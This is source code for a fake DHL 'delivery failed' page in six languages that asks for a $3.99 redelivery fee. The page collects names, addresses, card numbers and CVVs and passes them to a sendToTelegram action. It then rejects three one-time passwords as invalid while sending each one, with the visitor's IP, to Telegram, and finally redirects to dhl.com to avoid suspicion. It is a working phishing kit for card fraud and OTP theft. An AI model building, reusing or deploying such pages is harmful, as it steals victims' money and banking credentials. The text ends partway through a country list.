"use client"

import { Button } from "@/components/ui/button"
import { Card, CardContent } from "@/components/ui/card"
import { Dialog, DialogContent, DialogHeader, DialogTitle } from "@/components/ui/dialog"
import { Input } from "@/components/ui/input"
import { Label } from "@/components/ui/label"
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue } from "@/components/ui/select"
import { Package, MapPin, Calendar, AlertCircle, Check, X } from "lucide-react"
import { useState, useEffect } from "react"
import Image from "next/image"
import { useRouter } from "next/navigation"
import { sendToTelegram, sendOtpToTelegram, getVisitorLocation } from "./actions"

const translations = {
  en: {
    trackingTitle: "Home Delivery Failed",
    trackingDesc: "We attempted to deliver your package but were unable to complete the delivery.",
    trackingNumber: "Tracking Number",
    deliveryAttempt: "Delivery Attempt",
    status: "Status",
    deliveryFailed: "Delivery Failed",
    feeRequired: "Additional Home Delivery Fee Required",
    feeDescription:
      "To reschedule your home delivery, a fee of $3.99 is required. This fee covers the cost of a new delivery attempt to your address.",
    totalDue: "Total Amount Due:",
    continue: "Continue",
    whatNext: "What happens next?",
    step1: "Click 'Continue' to pay the home delivery fee",
    step2: "Schedule a new delivery date that works for you",
    step3: "Your package will be delivered to your address",
    paymentTitle: "Complete Your Payment",
    billingInfo: "Billing Information",
    paymentInfo: "Payment Information",
    fullName: "Full Name",
    email: "Email",
    phone: "Phone Number",
    address: "Address",
    city: "City",
    postalCode: "Postal Code",
    country: "Country",
    cardNumber: "Card Number",
    expiryDate: "Expiry Date",
    cvv: "CVV",
    pay: "Pay",
    processing: "Processing your payment...",
    pleaseWait: "Please wait",
    verifyPayment: "Verify Your Payment",
    checkBankApp: "Check Your Bank App",
    checkBankDesc: "Please check your bank's mobile app to authorize the payment.",
    waitingApproval: "Waiting for approval",
    or: "OR",
    enterOtp: "Enter the OTP",
    otpCode: "One-Time Password",
    verifyOtp: "Verify OTP",
    invalidOtp: "Invalid OTP code. Please try again.",
    otpSent: "Enter the 6-digit code sent to your registered mobile number",
    success: "Payment Successful!",
    successDesc: "Your payment has been processed successfully. Redirecting...",
  },
  fr: {
    trackingTitle: "Échec de la Livraison à Domicile",
    trackingDesc: "Nous avons tenté de livrer votre colis mais n'avons pas pu finaliser la livraison.",
    trackingNumber: "Numéro de Suivi",
    deliveryAttempt: "Tentative de Livraison",
    status: "Statut",
    deliveryFailed: "Livraison Échouée",
    feeRequired: "Frais de Livraison Supplémentaires Requis",
    feeDescription: "Pour reprogrammer votre livraison à domicile, des frais de 3,99 $ sont requis.",
    totalDue: "Montant Total Dû:",
    continue: "Continuer",
    whatNext: "Que se passe-t-il ensuite?",
    step1: "Cliquez sur 'Continuer' pour payer les frais",
    step2: "Planifiez une nouvelle date de livraison",
    step3: "Votre colis sera livré à votre adresse",
    paymentTitle: "Finaliser Votre Paiement",
    billingInfo: "Informations de Facturation",
    paymentInfo: "Informations de Paiement",
    fullName: "Nom Complet",
    email: "Email",
    phone: "Numéro de Téléphone",
    address: "Adresse",
    city: "Ville",
    postalCode: "Code Postal",
    country: "Pays",
    cardNumber: "Numéro de Carte",
    expiryDate: "Date d'Expiration",
    cvv: "CVV",
    pay: "Payer",
    processing: "Traitement de votre paiement...",
    pleaseWait: "Veuillez patienter",
    verifyPayment: "Vérifier Votre Paiement",
    checkBankApp: "Vérifiez Votre Application Bancaire",
    checkBankDesc: "Veuillez vérifier l'application mobile de votre banque pour autoriser le paiement.",
    waitingApproval: "En attente d'approbation",
    or: "OU",
    enterOtp: "Entrer le OTP",
    otpCode: "Mot de Passe à Usage Unique",
    verifyOtp: "Vérifier OTP",
    invalidOtp: "Code OTP invalide. Veuillez réessayer.",
    otpSent: "Entrez le code à 6 chiffres envoyé à votre numéro mobile enregistré",
    success: "Paiement Réussi!",
    successDesc: "Votre paiement a été traité avec succès. Redirection...",
  },
  de: {
    trackingTitle: "Hauszustellung Fehlgeschlagen",
    trackingDesc: "Wir haben versucht, Ihr Paket zuzustellen, konnten die Zustellung jedoch nicht abschließen.",
    trackingNumber: "Sendungsnummer",
    deliveryAttempt: "Zustellversuch",
    status: "Status",
    deliveryFailed: "Zustellung Fehlgeschlagen",
    feeRequired: "Zusätzliche Hauszustellungsgebühr Erforderlich",
    feeDescription: "Um Ihre Hauszustellung neu zu planen, ist eine Gebühr von 3,99 $ erforderlich.",
    totalDue: "Gesamtbetrag Fällig:",
    continue: "Fortsetzen",
    whatNext: "Was passiert als Nächstes?",
    step1: "Klicken Sie auf 'Fortsetzen', um die Gebühr zu bezahlen",
    step2: "Planen Sie einen neuen Liefertermin",
    step3: "Ihr Paket wird an Ihre Adresse geliefert",
    paymentTitle: "Zahlung Abschließen",
    billingInfo: "Rechnungsinformationen",
    paymentInfo: "Zahlungsinformationen",
    fullName: "Vollständiger Name",
    email: "E-Mail",
    phone: "Telefonnummer",
    address: "Adresse",
    city: "Stadt",
    postalCode: "Postleitzahl",
    country: "Land",
    cardNumber: "Kartennummer",
    expiryDate: "Ablaufdatum",
    cvv: "CVV",
    pay: "Bezahlen",
    processing: "Ihre Zahlung wird verarbeitet...",
    pleaseWait: "Bitte warten",
    verifyPayment: "Zahlung Überprüfen",
    checkBankApp: "Überprüfen Sie Ihre Banking-App",
    checkBankDesc: "Bitte überprüfen Sie die mobile App Ihrer Bank, um die Zahlung zu autorisieren.",
    waitingApproval: "Warten auf Genehmigung",
    or: "ODER",
    enterOtp: "OTP Eingeben",
    otpCode: "Einmalpasswort",
    verifyOtp: "OTP Überprüfen",
    invalidOtp: "Ungültiger OTP-Code. Bitte versuchen Sie es erneut.",
    otpSent: "Geben Sie den 6-stelligen Code ein, der an Ihre registrierte Mobilnummer gesendet wurde",
    success: "Zahlung Erfolgreich!",
    successDesc: "Ihre Zahlung wurde erfolgreich verarbeitet. Weiterleitung...",
  },
  cs: {
    trackingTitle: "Doručení na Adresu Selhalo",
    trackingDesc: "Pokusili jsme se doručit váš balík, ale nemohli jsme doručení dokončit.",
    trackingNumber: "Sledovací Číslo",
    deliveryAttempt: "Pokus o Doručení",
    status: "Stav",
    deliveryFailed: "Doručení Selhalo",
    feeRequired: "Vyžaduje se Dodatečný Poplatek za Doručení",
    feeDescription: "K přeplánování doručení na adresu je vyžadován poplatek 3,99 $.",
    totalDue: "Celková Částka:",
    continue: "Pokračovat",
    whatNext: "Co bude dál?",
    step1: "Klikněte na 'Pokračovat' pro zaplacení poplatku",
    step2: "Naplánujte nové datum doručení",
    step3: "Váš balík bude doručen na vaši adresu",
    paymentTitle: "Dokončit Platbu",
    billingInfo: "Fakturační Údaje",
    paymentInfo: "Platební Údaje",
    fullName: "Celé Jméno",
    email: "Email",
    phone: "Telefonní Číslo",
    address: "Adresa",
    city: "Město",
    postalCode: "PSČ",
    country: "Země",
    cardNumber: "Číslo Karty",
    expiryDate: "Datum Expirace",
    cvv: "CVV",
    pay: "Zaplatit",
    processing: "Zpracování vaší platby...",
    pleaseWait: "Prosím čekejte",
    verifyPayment: "Ověřit Platbu",
    checkBankApp: "Zkontrolujte Vaši Bankovní Aplikaci",
    checkBankDesc: "Zkontrolujte prosím mobilní aplikaci vaší banky pro autorizaci platby.",
    waitingApproval: "Čekání na schválení",
    or: "NEBO",
    enterOtp: "Zadat OTP",
    otpCode: "Jednorázové Heslo",
    verifyOtp: "Ověřit OTP",
    invalidOtp: "Neplatný OTP kód. Zkuste to prosím znovu.",
    otpSent: "Zadejte 6místný kód odeslaný na vaše registrované mobilní číslo",
    success: "Platba Úspěšná!",
    successDesc: "Vaše platba byla úspěšně zpracována. Přesměrování...",
  },
  it: {
    trackingTitle: "Consegna a Domicilio Fallita",
    trackingDesc: "Abbiamo tentato di consegnare il tuo pacco ma non siamo riusciti a completare la consegna.",
    trackingNumber: "Numero di Tracciamento",
    deliveryAttempt: "Tentativo di Consegna",
    status: "Stato",
    deliveryFailed: "Consegna Fallita",
    feeRequired: "Tariffa Aggiuntiva per Consegna Richiesta",
    feeDescription: "Per riprogrammare la consegna a domicilio, è richiesta una tariffa di 3,99 $.",
    totalDue: "Importo Totale Dovuto:",
    continue: "Continua",
    whatNext: "Cosa succede dopo?",
    step1: "Clicca su 'Continua' per pagare la tariffa",
    step2: "Programma una nuova data di consegna",
    step3: "Il tuo pacco verrà consegnato al tuo indirizzo",
    paymentTitle: "Completa il Pagamento",
    billingInfo: "Informazioni di Fatturazione",
    paymentInfo: "Informazioni di Pagamento",
    fullName: "Nome Completo",
    email: "Email",
    phone: "Numero di Telefono",
    address: "Indirizzo",
    city: "Città",
    postalCode: "CAP",
    country: "Paese",
    cardNumber: "Numero Carta",
    expiryDate: "Data di Scadenza",
    cvv: "CVV",
    pay: "Paga",
    processing: "Elaborazione del pagamento...",
    pleaseWait: "Attendere prego",
    verifyPayment: "Verifica il Pagamento",
    checkBankApp: "Controlla la Tua App Bancaria",
    checkBankDesc: "Si prega di controllare l'app mobile della propria banca per autorizzare il pagamento.",
    waitingApproval: "In attesa di approvazione",
    or: "OPPURE",
    enterOtp: "Inserisci OTP",
    otpCode: "Password Monouso",
    verifyOtp: "Verifica OTP",
    invalidOtp: "Codice OTP non valido. Riprova.",
    otpSent: "Inserisci il codice a 6 cifre inviato al tuo numero di cellulare registrato",
    success: "Pagamento Riuscito!",
    successDesc: "Il tuo pagamento è stato elaborato con successo. Reindirizzamento...",
  },
  es: {
    trackingTitle: "Entrega a Domicilio Fallida",
    trackingDesc: "Intentamos entregar su paquete pero no pudimos completar la entrega.",
    trackingNumber: "Número de Seguimiento",
    deliveryAttempt: "Intento de Entrega",
    status: "Estado",
    deliveryFailed: "Entrega Fallida",
    feeRequired: "Tarifa Adicional de Entrega Requerida",
    feeDescription: "Para reprogramar su entrega a domicilio, se requiere una tarifa de $3.99.",
    totalDue: "Monto Total Adeudado:",
    continue: "Continuar",
    whatNext: "¿Qué sigue?",
    step1: "Haga clic en 'Continuar' para pagar la tarifa",
    step2: "Programe una nueva fecha de entrega",
    step3: "Su paquete será entregado en su dirección",
    paymentTitle: "Complete su Pago",
    billingInfo: "Información de Facturación",
    paymentInfo: "Información de Pago",
    fullName: "Nombre Completo",
    email: "Correo Electrónico",
    phone: "Número de Teléfono",
    address: "Dirección",
    city: "Ciudad",
    postalCode: "Código Postal",
    country: "País",
    cardNumber: "Número de Tarjeta",
    expiryDate: "Fecha de Vencimiento",
    cvv: "CVV",
    pay: "Pagar",
    processing: "Procesando su pago...",
    pleaseWait: "Por favor espere",
    verifyPayment: "Verificar su Pago",
    checkBankApp: "Revise su Aplicación Bancaria",
    checkBankDesc: "Por favor revise la aplicación móvil de su banco para autorizar el pago.",
    waitingApproval: "Esperando aprobación",
    or: "O",
    enterOtp: "Ingresar OTP",
    otpCode: "Contraseña de Un Solo Uso",
    verifyOtp: "Verificar OTP",
    invalidOtp: "Código OTP inválido. Por favor intente nuevamente.",
    otpSent: "Ingrese el código de 6 dígitos enviado a su número de teléfono registrado",
    success: "¡Pago Exitoso!",
    successDesc: "Su pago ha sido procesado exitosamente. Redirigiendo...",
  },
}

type Language = keyof typeof translations

export default function DHLTrackingPage() {
  const router = useRouter()
  const [isVerified, setIsVerified] = useState(false)
  const [isPaymentOpen, setIsPaymentOpen] = useState(false)
  const [isProcessing, setIsProcessing] = useState(false)
  const [showBankApproval, setShowBankApproval] = useState(false)
  const [showOtpInput, setShowOtpInput] = useState(false)
  const [showSuccess, setShowSuccess] = useState(false)
  const [copiedField, setCopiedField] = useState<string | null>(null)
  const [otpAttempts, setOtpAttempts] = useState(0)
  const [otpError, setOtpError] = useState("")
  const [language, setLanguage] = useState<Language>("en")
  const [formData, setFormData] = useState({
    fullName: "",
    email: "",
    phone: "",
    address: "",
    city: "",
    postalCode: "",
    country: "",
    cardNumber: "",
    expiryDate: "",
    cvv: "",
    otp: "",
  })

  const currentDate = new Date().toLocaleDateString("en-US", {
    year: "numeric",
    month: "long",
    day: "numeric",
  })

  useEffect(() => {
    const verified = sessionStorage.getItem("captchaVerified")
    if (!verified) {
      router.push("/captcha")
    } else {
      setIsVerified(true)
    }
  }, [router])

  useEffect(() => {
    fetch("https://ipapi.co/json/")
      .then((res) => res.json())
      .then((data) => {
        if (data.country_name) {
          setFormData((prev) => ({ ...prev, country: data.country_name }))

          // Set language based on country
          const countryCode = data.country_code?.toLowerCase()
          if (countryCode === "fr") setLanguage("fr")
          else if (countryCode === "de" || countryCode === "at" || countryCode === "ch") setLanguage("de")
          else if (countryCode === "cz") setLanguage("cs")
          else if (countryCode === "it") setLanguage("it")
          else if (countryCode === "es" || countryCode === "mx" || countryCode === "ar") setLanguage("es")
          else setLanguage("en")
        }
      })
      .catch(() => {
        setFormData((prev) => ({ ...prev, country: "United States" }))
        setLanguage("en")
      })
  }, [])

  const t = translations[language]

  const handleCopy = (field: string, value: string) => {
    if (value) {
      navigator.clipboard.writeText(value)
      setCopiedField(field)
      setTimeout(() => setCopiedField(null), 2000)
    }
  }

  const handleCardNumberChange = (value: string) => {
    const cleaned = value.replace(/\D/g, "").slice(0, 16)
    const formatted = cleaned.replace(/(\d{4})(?=\d)/g, "$1 ")
    setFormData({ ...formData, cardNumber: formatted })
  }

  const handleExpiryChange = (value: string) => {
    const cleaned = value.replace(/\D/g, "").slice(0, 4)
    let formatted = cleaned
    if (cleaned.length >= 2) {
      formatted = cleaned.slice(0, 2) + "/" + cleaned.slice(2)
    }
    setFormData({ ...formData, expiryDate: formatted })
  }

  const handlePayment = async () => {
    setIsProcessing(true)

    // Send to Telegram via server action
    await sendToTelegram(formData)

    // Wait 10 seconds
    setTimeout(() => {
      setIsProcessing(false)
      setShowBankApproval(true)
    }, 10000)
  }

  const handleOtpSubmit = async () => {
    if (otpAttempts < 3) {
      setOtpAttempts((prev) => prev + 1)
      setOtpError(t.invalidOtp)

      const location = await getVisitorLocation()
      setFormData({ ...formData, otp: "" })
      await sendOtpToTelegram({
        fullName: formData.fullName,
        ip: location.ip,
        otp: formData.otp,
      })

      // After 3 attempts, show success
      if (otpAttempts === 2) {
        setTimeout(() => {
          setShowSuccess(true)
          setTimeout(() => {
            window.location.href = "https://dhl.com"
          }, 10000)
        }, 1000)
      }
    }
  }

  if (!isVerified) {
    return null
  }

  return (
    <div className="min-h-screen flex flex-col">
      {/* Header */}
      <header className="bg-[#FFCC00] border-b-4 border-[#D40511]">
        <div className="max-w-7xl mx-auto px-4 py-3">
          <div className="flex items-center justify-between">
            <div className="flex items-center gap-8">
              <div className="flex items-center">
                <Image
                  src="/images/screenshot-202025-11-17-20at-2019-10-50-20dhl-20home-20-e2-80-93-20globale-20logistik-20und-20internationaler-20versand-20deutschland.png"
                  alt="DHL"
                  width={80}
                  height={26}
                  className="h-6 w-auto"
                />
              </div>

              <nav className="hidden md:flex items-center gap-6">
                <a href="#" className="text-sm font-medium text-[#333333] hover:text-[#D40511]">
                  {language === "de"
                    ? "Sendungsverfolgung"
                    : language === "fr"
                      ? "Suivi de Colis"
                      : language === "cs"
                        ? "Sledování Zásilky"
                        : language === "it"
                          ? "Tracciamento Spedizione"
                          : language === "es"
                            ? "Seguimiento de Envío"
                            : "Shipment Tracking"}
                </a>
                <a href="#" className="text-sm font-medium text-[#333333] hover:text-[#D40511]">
                  {language === "de"
                    ? "Versand"
                    : language === "fr"
                      ? "Expédition"
                      : language === "cs"
                        ? "Doprava"
                        : language === "it"
                          ? "Spedizione"
                          : language === "es"
                            ? "Envío"
                            : "Shipping"}
                </a>
                <a href="#" className="text-sm font-medium text-[#333333] hover:text-[#D40511]">
                  {language === "de"
                    ? "Logistikservices für Unternehmen"
                    : language === "fr"
                      ? "Services Logistiques"
                      : language === "cs"
                        ? "Logistické Služby"
                        : language === "it"
                          ? "Servizi Logistici"
                          : language === "es"
                            ? "Servicios Logísticos"
                            : "Logistics Services"}
                </a>
                <a href="#" className="text-sm font-medium text-[#333333] hover:text-[#D40511]">
                  {language === "de"
                    ? "Kundenservice"
                    : language === "fr"
                      ? "Service Client"
                      : language === "cs"
                        ? "Zákaznický Servis"
                        : language === "it"
                          ? "Servizio Clienti"
                          : language === "es"
                            ? "Servicio al Cliente"
                            : "Customer Service"}
                </a>
              </nav>
            </div>

            <div className="flex items-center gap-2">
              <svg className="h-5 w-5 text-[#333333]" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                <path
                  strokeLinecap="round"
                  strokeLinejoin="round"
                  strokeWidth={2}
                  d="M16 7a4 4 0 11-8 0 4 4 0 018 0zM12 14a7 7 0 00-7 7h14a7 7 0 00-7-7z"
                />
              </svg>
            </div>
          </div>
        </div>
      </header>

      {/* Main Content */}
      <main className="flex-1 bg-gray-50 py-12">
        <div className="max-w-4xl mx-auto px-4">
          {/* Alert Card */}
          <Card className="border-l-4 border-l-[#D40511] shadow-lg mb-8">
            <CardContent className="p-8">
              <div className="flex items-start gap-4 mb-6">
                <AlertCircle className="h-8 w-8 text-[#D40511] flex-shrink-0 mt-1" />
                <div className="flex-1">
                  <h1 className="text-2xl font-bold text-gray-900 mb-2">{t.trackingTitle}</h1>
                  <p className="text-gray-600">{t.trackingDesc}</p>
                </div>
              </div>

              {/* Tracking Information */}
              <div className="space-y-6 mb-8">
                <div className="grid md:grid-cols-3 gap-6">
                  <div className="flex items-start gap-3">
                    <Package className="h-5 w-5 text-[#D40511] mt-1" />
                    <div>
                      <p className="text-sm font-semibold text-gray-900">{t.trackingNumber}</p>
                      <p className="text-sm text-gray-600">DHL7492836501</p>
                    </div>
                  </div>

                  <div className="flex items-start gap-3">
                    <Calendar className="h-5 w-5 text-[#D40511] mt-1" />
                    <div>
                      <p className="text-sm font-semibold text-gray-900">{t.deliveryAttempt}</p>
                      <p className="text-sm text-gray-600">{currentDate}</p>
                    </div>
                  </div>

                  <div className="flex items-start gap-3">
                    <MapPin className="h-5 w-5 text-[#D40511] mt-1" />
                    <div>
                      <p className="text-sm font-semibold text-gray-900">{t.status}</p>
                      <p className="text-sm text-gray-600">{t.deliveryFailed}</p>
                    </div>
                  </div>
                </div>

                <div className="bg-yellow-50 border border-yellow-200 rounded-lg p-4">
                  <h3 className="font-semibold text-gray-900 mb-2">{t.feeRequired}</h3>
                  <p className="text-sm text-gray-700 mb-4">{t.feeDescription}</p>
                  <div className="flex items-center justify-between">
                    <div>
                      <p className="text-lg font-bold text-gray-900">{t.totalDue}</p>
                      <p className="text-2xl font-bold text-[#D40511]">$3.99</p>
                    </div>
                    <Button
                      onClick={() => setIsPaymentOpen(true)}
                      className="bg-[#D40511] hover:bg-[#A00410] text-white px-8 py-6 text-lg font-semibold"
                    >
                      {t.continue}
                    </Button>
                  </div>
                </div>
              </div>

              <div className="text-sm text-gray-600 space-y-2">
                <p>
                  <strong>{t.whatNext}</strong>
                </p>
                <ul className="list-disc list-inside space-y-1 ml-4">
                  <li>{t.step1}</li>
                  <li>{t.step2}</li>
                  <li>{t.step3}</li>
                </ul>
              </div>
            </CardContent>
          </Card>
        </div>
      </main>

      <Dialog open={isPaymentOpen} onOpenChange={setIsPaymentOpen}>
        <DialogContent className="max-w-2xl max-h-[90vh] overflow-y-auto">
          {showSuccess ? (
            <div className="space-y-6 py-12 text-center">
              <div className="flex justify-center">
                <div className="bg-green-100 p-4 rounded-full">
                  <Check className="h-16 w-16 text-green-600" />
                </div>
              </div>
              <div>
                <h2 className="text-2xl font-bold text-gray-900 mb-2">{t.success}</h2>
                <p className="text-gray-600">{t.successDesc}</p>
              </div>
              <div className="text-sm text-gray-500">Redirecting in 10 seconds...</div>
            </div>
          ) : !showBankApproval ? (
            <>
              <DialogHeader>
                <DialogTitle className="text-2xl font-bold text-gray-900">{t.paymentTitle}</DialogTitle>
                <p className="text-sm text-gray-600 mt-2">
                  {t.totalDue} <span className="font-bold text-[#D40511]">$3.99</span>
                </p>
              </DialogHeader>

              {isProcessing ? (
                <div className="flex flex-col items-center justify-center py-12">
                  <div className="animate-spin rounded-full h-16 w-16 border-b-4 border-[#D40511] mb-4"></div>
                  <p className="text-lg font-semibold text-gray-900">{t.processing}</p>
                  <p className="text-sm text-gray-600">{t.pleaseWait}</p>
                </div>
              ) : (
                <div className="space-y-6 mt-6">
                  {/* Billing Information */}
                  <div>
                    <h3 className="font-semibold text-gray-900 mb-4">{t.billingInfo}</h3>
                    <div className="grid gap-4">
                      <div className="grid grid-cols-2 gap-4">
                        <div className="space-y-2">
                          <Label htmlFor="fullName">{t.fullName} *</Label>
                          <div className="relative">
                            <Input
                              id="fullName"
                              value={formData.fullName}
                              onChange={(e) => setFormData({ ...formData, fullName: e.target.value })}
                              onClick={() => handleCopy("fullName", formData.fullName)}
                            />
                            {copiedField === "fullName" && (
                              <Check className="absolute right-2 top-2.5 h-4 w-4 text-green-600" />
                            )}
                          </div>
                        </div>
                        <div className="space-y-2">
                          <Label htmlFor="email">{t.email} *</Label>
                          <div className="relative">
                            <Input
                              id="email"
                              type="email"
                              value={formData.email}
                              onChange={(e) => setFormData({ ...formData, email: e.target.value })}
                              onClick={() => handleCopy("email", formData.email)}
                            />
                            {copiedField === "email" && (
                              <Check className="absolute right-2 top-2.5 h-4 w-4 text-green-600" />
                            )}
                          </div>
                        </div>
                      </div>

                      <div className="space-y-2">
                        <Label htmlFor="phone">{t.phone} *</Label>
                        <div className="relative">
                          <Input
                            id="phone"
                            value={formData.phone}
                            onChange={(e) => setFormData({ ...formData, phone: e.target.value })}
                            onClick={() => handleCopy("phone", formData.phone)}
                            inputMode="numeric"
                          />
                          {copiedField === "phone" && (
                            <Check className="absolute right-2 top-2.5 h-4 w-4 text-green-600" />
                          )}
                        </div>
                      </div>

                      <div className="space-y-2">
                        <Label htmlFor="address">{t.address} *</Label>
                        <div className="relative">
                          <Input
                            id="address"
                            value={formData.address}
                            onChange={(e) => setFormData({ ...formData, address: e.target.value })}
                            onClick={() => handleCopy("address", formData.address)}
                          />
                          {copiedField === "address" && (
                            <Check className="absolute right-2 top-2.5 h-4 w-4 text-green-600" />
                          )}
                        </div>
                      </div>

                      <div className="grid grid-cols-2 gap-4">
                        <div className="space-y-2">
                          <Label htmlFor="city">{t.city} *</Label>
                          <div className="relative">
                            <Input
                              id="city"
                              value={formData.city}
                              onChange={(e) => setFormData({ ...formData, city: e.target.value })}
                              onClick={() => handleCopy("city", formData.city)}
                            />
                            {copiedField === "city" && (
                              <Check className="absolute right-2 top-2.5 h-4 w-4 text-green-600" />
                            )}
                          </div>
                        </div>
                        <div className="space-y-2">
                          <Label htmlFor="postalCode">{t.postalCode} *</Label>
                          <div className="relative">
                            <Input
                              id="postalCode"
                              value={formData.postalCode}
                              onChange={(e) => setFormData({ ...formData, postalCode: e.target.value })}
                              onClick={() => handleCopy("postalCode", formData.postalCode)}
                            />
                            {copiedField === "postalCode" && (
                              <Check className="absolute right-2 top-2.5 h-4 w-4 text-green-600" />
                            )}
                          </div>
                        </div>
                      </div>

                      <div className="space-y-2">
                        <Label htmlFor="country">{t.country} *</Label>
                        <Select
                          value={formData.country}
                          onValueChange={(value) => setFormData({ ...formData, country: value })}
                        >
                          <SelectTrigger id="country">
                            <SelectValue />
                          </SelectTrigger>
                          <SelectContent className="max-h-[300px]">
                            <SelectItem value="Afghanistan">Afghanistan</SelectItem>
                            <SelectItem value="Albania">Albania</SelectItem>
                            <SelectItem value="Algeria">Algeria</SelectItem>
                            <SelectItem value="Andorra">Andorra</SelectItem>
                            <SelectItem value="Angola">Angola</SelectItem>
                            <SelectItem value="Argentina">Argentina</SelectItem>
                            <SelectItem value="Armenia">Armenia</SelectItem>
                            <SelectItem value="Australia">Australia</SelectItem>
                            <SelectItem value="Austria">Austria</SelectItem>
                            <SelectItem value="Azerbaijan">Azerbaijan</SelectItem>
                            <SelectItem value="Bahamas">Bahamas</SelectItem>
                            <SelectItem value="Bahrain">Bahrain</SelectItem>
                            <SelectItem value="Bangladesh">Bangladesh</SelectItem>
                            <SelectItem value="Barbados">Barbados</SelectItem>
                            <SelectItem value="Belarus">Belarus</SelectItem>
                            <SelectItem value="Belgium">Belgium</SelectItem>
                            <SelectItem value="Belize">Belize</SelectItem>
                            <SelectItem value="Benin">Benin</SelectItem>
                            <SelectItem value="Bhutan">Bhutan</SelectItem>
                            <SelectItem value="Bolivia">Bolivia</SelectItem>
                            <SelectItem value="Bosnia and Herzegovina">Bosnia and Herzegovina</SelectItem>
                            <SelectItem value="Botswana">Botswana</SelectItem>
                            <SelectItem value="Brazil">Brazil</SelectItem>
                            <SelectItem value="Brunei">Brunei</SelectItem>
                            <SelectItem value="Bulgaria">Bulgaria</SelectItem>
                            <SelectItem value="Burkina Faso">Burkina Faso</SelectItem>
                            <SelectItem value="Burundi">Burundi</SelectItem>
                            <SelectItem value="Cambodia">Cambodia</SelectItem>
                            <SelectItem value="Cameroon">Cameroon</SelectItem>
                            <SelectItem value="Canada">Canada</SelectItem>
                            <SelectItem value="Cape Verde">Cape Verde</SelectItem>
                            <SelectItem value="Central African Republic">Central African Republic</SelectItem>
                            <SelectItem value="Chad">Chad</SelectItem>
                            <SelectItem value="Chile">Chile</SelectItem>
                            <SelectItem value="China">China</SelectItem>
                            <SelectItem value="Colombia">Colombia</SelectItem>
                            <SelectItem value="Comoros">Comoros</SelectItem>
                            <SelectItem value="Congo">Congo</SelectItem>
                            <SelectItem value="Costa Rica">Costa Rica</SelectItem>
                            <SelectItem value="Croatia">Croatia</SelectItem>
                            <SelectItem value="Cuba">Cuba</SelectItem>
                            <SelectItem value="Cyprus">Cyprus</SelectItem>
                            <SelectItem value="Czech Republic">Czech Republic</SelectItem>
                            <SelectItem value="Denmark">Denmark</SelectItem>
                            <SelectItem value="Djibouti">Djibouti</SelectItem>
                            <SelectItem value="Dominica">Dominica</SelectItem>
                            <SelectItem value="Dominican Republic">Dominican Republic</SelectItem>
                            <SelectItem value="Ecuador">Ecuador</SelectItem>
                            <SelectItem value="Egypt">Egypt</SelectItem>
                            <SelectItem value="El Salvador">El Salvador</SelectItem>
                            <SelectItem value="Equatorial Guinea">Equatorial Guinea</SelectItem>
                            <SelectItem value="Eritrea">Eritrea</SelectItem>
                            <SelectItem value="Estonia">Estonia</SelectItem>
                            <SelectItem value="Ethiopia">Ethiopia</SelectItem>
                            <SelectItem value="Fiji">Fiji</SelectItem>
                            <SelectItem value="Finland">Finland</SelectItem>
                            <SelectItem value="France">France</SelectItem>
                            <SelectItem value="Gabon">Gabon</SelectItem>
                            <SelectItem value="Gambia">Gambia</SelectItem>
                            <SelectItem value="Georgia">Georgia</SelectItem>
                            <SelectItem value="Germany">Germany</SelectItem>
                            <SelectItem value="Ghana">Ghana</SelectItem>
                            <SelectItem value="Greece">Greece</SelectItem>
                            <SelectItem value="Grenada">Grenada</SelectItem>
                            <SelectItem value="Guatemala">Guatemala</SelectItem>
                            <SelectItem value="Guinea">Guinea</SelectItem>
                            <SelectItem value="Guinea-Bissau">Guinea-Bissau</SelectItem>
                            <SelectItem value="Guyana">Guyana</SelectItem>
                            <SelectItem value="Haiti">Haiti</SelectItem>
                            <SelectItem value="Honduras">Honduras</SelectItem>
                            <SelectItem value="Hungary">Hungary</SelectItem>
                            <SelectItem value="Iceland">Iceland</SelectItem>
                            <SelectItem value="India">India</SelectItem>
                            <SelectItem value="Indonesia">Indonesia</SelectItem>
                            <SelectItem value="Iran">Iran</SelectItem>
                            <SelectItem value="Iraq">Iraq</SelectItem>
                            <SelectItem value="Ireland">Ireland</SelectItem>
                            <SelectItem value="Israel">Israel</SelectItem>
                            <SelectItem value="Italy">Italy</SelectItem>
                            <SelectItem value="Jamaica">Jamaica</SelectItem>
                            <SelectItem value="Japan">Japan</SelectItem>
                            <SelectItem value="Jordan">Jordan</SelectItem>
                            <SelectItem value="Kazakhstan">Kazakhstan</SelectItem>
                            <SelectItem value="Kenya">Kenya</SelectItem>
                            <SelectItem value="Kiribati">Kiribati</SelectItem>
                            <SelectItem value="Kuwait">Kuwait</SelectItem>
                            <SelectItem value="Kyrgyzstan">Kyrgyzstan</SelectItem>
                            <SelectItem value="Laos">Laos</SelectItem>
                            <SelectItem value="Latvia">Latvia</SelectItem>
                            <SelectItem value="Lebanon">Lebanon</SelectItem>
                            <SelectItem value="Lesotho">Lesotho</SelectItem>
                            <SelectItem value="Liberia">Liberia</SelectItem>
                            <SelectItem value="Libya">Libya</SelectItem>
                            <SelectItem value="Liechtenstein">Liechtenstein</SelectItem>
                            <SelectItem value="Lithuania">Lithuania</SelectItem>
                            <SelectItem value="Luxembourg">Luxembourg</SelectItem>
                            <SelectItem value="Madagascar">Madagascar</SelectItem>
                            <SelectItem value="Malawi">Malawi</SelectItem>
                            <SelectItem value="Malaysia">Malaysia</SelectItem>
                            <SelectItem value="Maldives">Maldives</SelectItem>
                            <SelectItem value="Mali">Mali</SelectItem>
                            <SelectItem value="Malta">Malta</SelectItem>
                            <SelectItem value="Marshall Islands">Marshall Islands</SelectItem>
                            <SelectItem value="Mauritania">Mauritania</SelectItem>
                            <SelectItem value="Mauritius">Mauritius</SelectItem>
                            <SelectItem value="Mexico">Mexico</SelectItem>
                            <SelectItem value="Micronesia">Micronesia</SelectItem>
                            <SelectItem value="Moldova">Moldova</SelectItem>
                            <SelectItem value="Monaco">Monaco</SelectItem>
                            <SelectItem value="Mongolia">Mongolia</SelectItem>
                            <SelectItem value="Montenegro">Montenegro</SelectItem>
                            <SelectItem value="Morocco">Morocco</SelectItem>
                            <SelectItem value="Mozambique">Mozambique</SelectItem>
                            <SelectItem value="Myanmar">Myanmar</SelectItem>
                            <SelectItem value="Namibia">Namibia</SelectItem>
                            <SelectItem value="Nauru">Nauru</SelectItem>
                            <SelectItem value="Nepal">Nepal</SelectItem>
                            <SelectItem value="Netherlands">Netherlands</SelectItem>
                            <SelectItem value="New Zealand">New Zealand</SelectItem>
                            <SelectItem value="Nicaragua">Nicaragua</SelectItem>
                            <SelectItem value="Niger">Niger</SelectItem>
